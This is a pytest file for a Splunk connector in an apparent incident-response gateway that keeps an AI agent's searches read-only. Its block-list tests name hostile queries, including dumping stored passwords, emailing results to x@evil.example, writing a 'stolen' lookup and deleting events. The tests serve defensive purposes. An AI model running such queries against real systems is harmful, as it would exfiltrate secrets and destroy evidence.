import json
from urllib.parse import parse_qs

import httpx
import pytest

from fakes import platform_fields

from switchboard import engine as engine_mod
from switchboard.connectors import splunk
from switchboard.connectors.splunk import SplunkConnector
from switchboard.engine import Engine
from switchboard.gateway import Gateway
from switchboard.util import Refused, SwitchboardError

RESULTS = [{"_time": "2026-12-30T10:00:00Z", "user": "alice", "count": "3"},
           {"_time": "2026-12-30T11:00:00Z", "user": "bob", "count": "1"},
           {"_time": "2026-12-30T12:00:00Z", "user": "carol", "count": "7"}]


class FakeSplunk:
    def __init__(self, prefix="", parser_commands=None, parser_status=200, job_state="DONE", done_after=1,
                 capabilities=("search", "list_inputs")):
        self.prefix = prefix
        self.requests: list[httpx.Request] = []
        self.parser_commands = parser_commands
        self.parser_status = parser_status
        self.job_state = job_state
        self.done_after = done_after
        self.polls = 0
        self.capabilities = list(capabilities)
        self.created: list[dict] = []

    def handler(self, request: httpx.Request) -> httpx.Response:
        self.requests.append(request)
        path = request.url.path
        assert path.startswith(self.prefix), path
        path = path[len(self.prefix):]
        form = {k: v[0] for k, v in parse_qs(request.content.decode()).items()} if request.content else {}
        q = dict(request.url.params)
        if path == "/services/auth/login":
            if form.get("password") != "pw":
                return httpx.Response(401, json={"messages": [{"type": "WARN", "text": "Login failed"}]})
            return httpx.Response(200, json={"sessionKey": "SK1"})
        if path == "/services/search/v2/parser":
            if self.parser_status != 200:
                return httpx.Response(self.parser_status, json={"messages": [{"text": "forbidden"}]})
            cmds = self.parser_commands or [{"command": "search"}, {"command": "stats"}]
            return httpx.Response(200, json={"commands": cmds})
        if path == "/services/search/v2/jobs" and request.method == "POST":
            self.created.append(form)
            if "badcommand" in form.get("search", ""):
                return httpx.Response(400, json={"messages": [{"type": "FATAL",
                                                               "text": "Unknown search command 'badcommand'."}]})
            return httpx.Response(201, json={"sid": "1700.1"})
        if path == "/services/search/jobs/1700.1":
            self.polls += 1
            done = self.polls >= self.done_after
            content = {"isDone": done, "dispatchState": self.job_state if done else "RUNNING",
                       "resultCount": len(RESULTS), "eventCount": 42, "scanCount": 420, "runDuration": 1.5,
                       "messages": [{"type": "FATAL", "text": "Error in 'search' command: boom"}]
                       if self.job_state == "FAILED" else []}
            return httpx.Response(200, json={"entry": [{"content": content}]})
        if path == "/services/search/v2/jobs/1700.1/results":
            off, count = int(q.get("offset", 0)), int(q.get("count", 0))
            rows = RESULTS[off:off + count] if count else RESULTS[off:]
            return httpx.Response(200, json={"fields": [{"name": "_time"}, {"name": "user"}, {"name": "count"}],
                                             "results": rows})
        if path == "/services/search/jobs/1700.1/control":
            return httpx.Response(200, json={"messages": [{"text": "Search job cancelled."}]})
        if path == "/services/data/indexes":
            return httpx.Response(200, json={"entry": [
                {"name": "main", "content": {"totalEventCount": "10", "currentDBSizeMB": 5,
                                             "minTime": "2026-01-01", "maxTime": "2026-12-30", "datatype": "event",
                                             "disabled": False}}]})
        if path == "/services/authentication/current-context":
            return httpx.Response(200, json={"entry": [{"content": {
                "username": "ir_reader", "roles": ["ir_read"], "capabilities": self.capabilities}}]})
        return httpx.Response(404, json={"messages": [{"text": f"no route {request.method} {path}"}]})


# ------------------------------------------------------------------ SPL guard
@pytest.mark.parametrize("spl", [
    "index=main sourcetype=WinEventLog EventCode=4624 | stats count by user",
    "| tstats count where index=* by sourcetype",
    'index=main | eval note="earliest=-1y | collect"',
    "index=main [search index=dns query=evil.example | fields src]",
    "index=main | stats latest(_time) as latest by host",
    "index=main ``` look at logons ``` | stats count by user | sort - count | head 20",
    'index=main | rex field=_raw "user=(?<user>\\w+)" | table _time user',
    "| inputlookup assets.csv | search priority=high",
    "index=main | lookup assets ip as src OUTPUT owner",
    "| metadata type=sourcetypes index=main",
])
def test_guard_allows_reads(spl):
    splunk.check_spl(spl)


@pytest.mark.parametrize("spl", [
    "index=main | outputlookup stolen.csv",
    "index=main | OutputLookup stolen.csv",
    "index=main | collect index=summary",
    "| rest /services/storage/passwords",
    "index=main [search index=x | sendemail to=a@example.com]",
    "index=main | delete",
    "| savedsearch nightly",
    "index=main | script python x",
    "index=main earliest=-1y",
    "index=main | tstats count where index=x latest=now",
    "index=main | dbxquery query=\"drop table x\"",
    # reviewer findings: searches hidden in strings, comments, unknown commands, deprecated time modifiers
    'index=main | map search="| outputlookup evil.csv"',
    'index=main | map search="search * | sendemail to=x@evil.example"',
    "| from savedsearch:nightly",
    "index=main | outputtelemetry input=x",
    "index=main | ldapmodify",
    'index=main ``` " ``` | outputlookup evil.csv | eval a="x"',
    'index=main | eval a="unbalanced',
    "index=main daysago=3650",
    "index=main | loadjob savedsearch=admin:search:nightly",
])
def test_guard_blocks(spl):
    with pytest.raises(Refused):
        splunk.check_spl(spl)


def test_is_costly():
    c = SplunkConnector()
    assert c.is_costly(None, "error", {})
    assert c.is_costly(None, "index=* error", {})
    assert not c.is_costly(None, "index=main error", {})
    assert not c.is_costly(None, "| tstats count where index=main by host", {})
    for spl in ("index=main OR index=*", "NOT index=main", "index!=main", "index=m*", "error index=\"*\"",
                "| multisearch [search index=*] [search index=*]", "| union [search *]",
                "index=main [search error | fields host]"):
        assert c.is_costly(None, spl, {}), spl
    assert not c.is_costly(None, "index=main [search index=dns | fields src]", {})
    assert not c.is_costly(None, "index IN (main, dns) error", {})


# ------------------------------------------------------------------ allow-list
def test_allow_list():
    c = SplunkConnector()
    u = "https://sp.test:8089/services"
    assert c.check_http("POST", f"{u}/search/v2/jobs", None, {"search": "search index=main", "output_mode": "json"})
    assert c.check_http("GET", f"{u}/search/jobs/1700.1", None, None)
    assert c.check_http("POST", f"{u}/search/jobs/1700.1/control", None, {"action": "cancel", "output_mode": "json"})
    assert c.check_http("GET", "https://sp.test:8000/en-US/splunkd/__raw/services/data/indexes", None, None)
    with pytest.raises(Refused):  # query-string params are checked too
        c.check_http("GET", f"{u}/search/v2/jobs/1700.1/results", {"search": "| outputlookup x"}, None)
    assert c.check_http("GET", f"{u}/search/v2/jobs/1700.1/results", {"output_mode": "json", "count": 2, "offset": 0}, None)
    for method, url, body in [
        ("DELETE", f"{u}/search/jobs/1700.1", None),
        ("POST", f"{u}/search/jobs/1700.1/control", {"action": "setttl"}),
        ("POST", f"{u}/search/v2/jobs", {"search": "search index=main | outputlookup x"}),
        ("POST", f"{u}/search/v2/jobs", {"search": "search index=main", "dispatch.ttl": "999999"}),
        ("POST", f"{u}/saved/searches", {"name": "x", "search": "index=main"}),
        ("POST", f"{u}/data/indexes", {"name": "x"}),
        ("GET", f"{u}/storage/passwords", None),
        ("GET", f"http://sp.test:8089/services/data/indexes", None),
        ("GET", f"{u}/search/jobs/export", None),
        ("GET", f"{u}/search/v2/jobs/oneshot", None),
        ("GET", f"{u}/search/jobs/1700.1/results?search=x", None),
    ]:
        with pytest.raises(Refused):
            c.check_http(method, url, None, body)


# ------------------------------------------------------------------ through the engine
def make(parts, mode="rest", secret=None, fake=None):
    fake = fake or FakeSplunk(prefix="/en-US/splunkd/__raw" if mode == "web" else "")
    repo = parts.repo
    repo.create_case("CASE1", "t", "auto", "admin")
    url = "https://sp.test:8089" if mode == "rest" else "https://sp.test:8000"
    method = "session_cookie" if mode == "web" else "basic"
    conn = repo.create_connection("CASE1", "spl", "splunk", {"url": url, "mode": mode}, method, "admin")
    repo.put_credential(conn["id"], method, secret or {"type": "session_key", "value": "SK1"}, "admin")
    eng = Engine(repo, Gateway(repo, httpx.MockTransport(fake.handler)), parts.evidence, wait_seconds=5)
    agent = repo.resolve_agent_key(repo.create_agent_key("CASE1", "claude", "admin"))
    return eng, agent, fake


@pytest.fixture(autouse=True)
def fast(monkeypatch):
    monkeypatch.setattr(splunk, "POLL_SECONDS", (0.01,))
    monkeypatch.setattr(splunk, "PAGE", 2)


def test_query_runs_job_and_pages_results(parts):
    eng, agent, fake = make(parts, fake=FakeSplunk(done_after=2))
    out = eng.submit(agent, "spl", "index=main EventCode=4624 | stats count by user", "logons",
                     "2026-12-29T00:00:00Z", "2026-12-30T00:00:00Z")
    assert out["status"] == "succeeded", out
    assert platform_fields(out["columns"]) == ["_time", "user", "count"]
    assert [r["user"] for r in out["rows"]] == ["alice", "bob", "carol"]
    job = fake.created[0]
    assert job["search"] == "search index=main EventCode=4624 | stats count by user"
    assert job["earliest_time"] == "1798502400" and job["latest_time"] == "1798588800"
    assert out["stats"]["scanCount"] == 420
    assert all(r.headers["authorization"] == "Splunk SK1" for r in fake.requests)


def test_web_mode_uses_cookie_and_form_key(parts):
    secret = {"type": "cookie", "cookie": "splunkd_8000=abc; splunkweb_csrf_token_8000=TOK", "form_key": "TOK"}
    eng, agent, fake = make(parts, mode="web", secret=secret)
    out = eng.submit(agent, "spl", "index=main | head 5", "peek", "-1h")
    assert out["status"] == "succeeded", out
    post = next(r for r in fake.requests if r.method == "POST")
    assert post.headers["x-splunk-form-key"] == "TOK"
    assert "splunkd_8000=abc" in post.headers["cookie"]


def test_macro_expanding_to_write_command_is_refused(parts):
    fake = FakeSplunk(parser_commands=[{"command": "search"}, {"command": "collect", "args": "index=summary"}])
    eng, agent, fake = make(parts, fake=fake)
    out = eng.submit(agent, "spl", "index=main `evil_macro`", "macro", "-1h")
    assert out["status"] == "failed" and "collect" in out["error"]
    assert fake.created == []


def test_macro_without_parser_refused_plain_query_runs(parts):
    eng, agent, fake = make(parts, fake=FakeSplunk(parser_status=403))
    out = eng.submit(agent, "spl", "index=main `sysmon`", "macro", "-1h")
    assert out["status"] == "failed" and "macro" in out["error"]
    out = eng.submit(agent, "spl", "index=main | head 1", "plain", "-1h")
    assert out["status"] == "succeeded", out


def test_failed_job_reports_splunk_messages(parts):
    eng, agent, _ = make(parts, fake=FakeSplunk(job_state="FAILED"))
    out = eng.submit(agent, "spl", "index=main | head 1", "x", "-1h")
    assert out["status"] == "failed" and "boom" in out["error"]


def test_bad_spl_is_http_400_error(parts):
    eng, agent, _ = make(parts)
    out = eng.submit(agent, "spl", 'index=main | eval x="badcommand"', "x", "-1h")
    assert out["status"] == "failed" and "HTTP 400" in out["error"] and "badcommand" in out["error"]
    refused = eng.submit(agent, "spl", "index=main | badcommand", "x", "-1h")  # unknown commands never reach Splunk
    assert refused["status"] == "refused" and refused["check"] == "guard"


def test_timeout_cancels_the_job(parts, monkeypatch):
    monkeypatch.setattr(engine_mod, "QUERY_TIMEOUT_SECONDS", 0.2)
    eng, agent, fake = make(parts, fake=FakeSplunk(done_after=10_000))
    out = eng.submit(agent, "spl", "index=main | head 1", "x", "-1h")
    eng.wait("CASE1", out["query_id"], 5)
    q = eng.get(agent, out["query_id"])
    assert q["status"] == "failed" and "timed out" in q["error"]
    control = [r for r in fake.requests if r.url.path.endswith("/control")]
    assert control and parse_qs(control[0].content.decode())["action"] == ["cancel"]


def test_describe_indexes(parts):
    eng, agent, _ = make(parts)
    out = eng.submit(agent, "spl", "indexes", "discovery", tool="describe")
    assert out["status"] == "succeeded", out
    assert out["rows"][0]["name"] == "main"


@pytest.mark.parametrize("caps,expected", [(("search",), False), (("search", "edit_user"), True),
                                          (("admin_all_objects",), True)])
def test_probe_write_capable(parts, caps, expected):
    eng, agent, fake = make(parts, fake=FakeSplunk(capabilities=caps))
    conn = parts.repo.get_connection("CASE1", "spl")
    res = SplunkConnector().probe(eng.gateway.context(conn))
    assert res["write_capable"] is expected and res["identity"] == "ir_reader"


# ------------------------------------------------------------------ sign-in
def test_sign_in_basic_and_cookie():
    c = SplunkConnector()
    fake = FakeSplunk()
    http = httpx.Client(transport=httpx.MockTransport(fake.handler))
    rest = {"config": c.validate_config({"url": "https://sp.test:8089"})}
    assert c.sign_in(rest, "basic", {"username": "u", "password": "pw"}, http) == \
        {"type": "session_key", "value": "SK1", "username": "u"}
    kept = c.sign_in(rest, "basic", {"username": "u", "password": "pw", "store_password": "yes"}, http)
    assert kept["type"] == "basic" and c.auth(kept, rest).headers["Authorization"].startswith("Basic ")
    with pytest.raises(SwitchboardError):
        c.sign_in(rest, "basic", {"username": "u", "password": "nope"}, http)
    web = {"config": c.validate_config({"url": "https://sp.test:8000", "mode": "web"})}
    with pytest.raises(SwitchboardError):
        c.sign_in(web, "session_cookie", {"cookie": "splunkd_8000=abc"}, http)
    got = c.sign_in(web, "session_cookie", {"cookie": "splunkd_8000=abc; splunkweb_csrf_token_8000=TOK"}, http)
    assert got["form_key"] == "TOK"
    assert c.auth(got, web).headers["X-Splunk-Form-Key"] == "TOK"
